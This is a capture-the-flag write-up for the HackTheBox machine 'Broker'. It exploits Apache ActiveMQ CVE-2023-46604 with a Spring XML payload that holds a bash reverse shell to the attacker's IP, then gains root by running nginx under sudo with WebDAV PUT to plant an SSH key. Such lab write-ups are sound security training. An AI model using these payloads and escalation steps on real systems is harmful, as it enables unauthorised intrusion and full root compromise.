---
description: >-
  Broker HackTheBox Easy Linux machine writeup covering ActiveMQ CVE-2023-46604
  remote code execution and Nginx sudo privilege escalation.
icon: linux
---

# Broker HackTheBox Writeup: ActiveMQ RCE and Nginx Sudo Abuse

{% embed url="https://app.hackthebox.com/machines/Broker" %}

{% hint style="warning" %}
**Skills:**

* Apache ActiveMQ CVE-2023-46604 remote code execution
* Nginx configuration abuse through `sudo`
* SSH authorized-keys persistence
{% endhint %}

## Reconnaissance

Create a workspace for scan output, content, scripts, and exploits. The target is `10.129.230.87`.

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.230.87
```

<figure><img src="../../.gitbook/assets/image (3228).png" alt=""><figcaption></figcaption></figure>

Run a full TCP scan to identify exposed services.

```bash
nmap -p- --open -n -Pn --min-rate 5000 -vvv 10.129.230.87 -oG allPorts
```

The scan identifies ports `22`, `80`, `1883`, `5672`, `8161`, `45297`, `61613`, `61614`, and `61616`.

<figure><img src="../../.gitbook/assets/image (3229).png" alt=""><figcaption></figcaption></figure>

Enumerate the detected services and their versions.

```bash
nmap -sCV -p22,80,1883,5672,8161,45297,61613,61614,61616 10.129.230.87 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (3230).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (3258).png" alt=""><figcaption></figcaption></figure>

The web interface exposes the default `admin:admin` credentials. The service is Apache ActiveMQ.

<figure><img src="../../.gitbook/assets/image (3260).png" alt=""><figcaption></figcaption></figure>

The installed ActiveMQ version is vulnerable to [CVE-2023-46604](https://nvd.nist.gov/vuln/detail/CVE-2023-46604). This vulnerability allows remote code execution by loading a malicious Spring XML configuration.

Use the following proof of concept.

{% embed url="https://github.com/rootsecdev/CVE-2023-46604" %}

## Initial access

### Prepare the listener

Start a listener on port `4444`.

```bash
nc -nvlp 4444
```

Modify the Linux payload in `poc-linux.xml` with your VPN address and listener port.

```xml
<?xml version="1.0" encoding="UTF-8" ?>
<beans xmlns="http://www.springframework.org/schema/beans"
   xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
   xsi:schemaLocation="
 http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
        <constructor-arg>
        <list>
            <value>bash</value>
            <value>-c</value>
            <!-- This command will give a reverse shell on port 9001. HTML Entity Encoded. Change IP as needed -->
            <value>bash -i &#x3E;&#x26; /dev/tcp/10.10.15.2/4444 0&#x3E;&#x26;1</value>
        </list>
        </constructor-arg>
    </bean>
</beans>
```

Serve the XML payload from the directory containing `poc-linux.xml`.

```bash
python3 -m http.server 8080
```

Run the proof of concept. Replace the target and attacker IP addresses if needed.

```bash
go run main.go -i 10.129.230.87 -p 61616 -u http://10.10.15.2:8080/poc-linux.xml
```

<figure><img src="../../.gitbook/assets/image (3261).png" alt=""><figcaption></figcaption></figure>

The target connects back with a shell. Upgrade it to an interactive TTY.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press Ctrl+Z.
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### User flag

Retrieve the user flag.

<figure><img src="../../.gitbook/assets/image (3263).png" alt=""><figcaption></figcaption></figure>

## Privilege escalation

Check the current user's sudo permissions. The output shows that `nginx` can run with `sudo`.

<figure><img src="../../.gitbook/assets/image (3264).png" alt=""><figcaption></figcaption></figure>

Create a temporary Nginx configuration. It runs the master process as `root`, serves the filesystem from `/`, and enables WebDAV `PUT`.

```bash
cat > /tmp/nginx_pwn.conf <<'EOF'
user root;
worker_processes 4;
pid /tmp/nginx.pid;
events {
        worker_connections 768;
}
http {
	server {
	        listen 1339;
	        root /;
	        autoindex on;
	        dav_methods PUT;
	}
}
EOF
```

Start Nginx with the custom configuration.

```bash
sudo nginx -c /tmp/nginx_pwn.conf
```

Generate an SSH key pair.

```bash
ssh-keygen
```

<figure><img src="../../.gitbook/assets/image (3265).png" alt=""><figcaption></figcaption></figure>

Upload the public key to root's `authorized_keys` file through the writable WebDAV endpoint.

```bash
curl -X PUT localhost:1339/root/.ssh/authorized_keys -d "$(cat .ssh/id_rsa.pub)"
```

Connect to the local SSH service as `root` with the generated private key.

```bash
ssh root@127.0.0.1 -i .ssh/id_rsa
```

<figure><img src="../../.gitbook/assets/image (3266).png" alt=""><figcaption></figcaption></figure>

### Root flag

Retrieve the root flag.

<figure><img src="../../.gitbook/assets/image (3273).png" alt=""><figcaption></figcaption></figure>
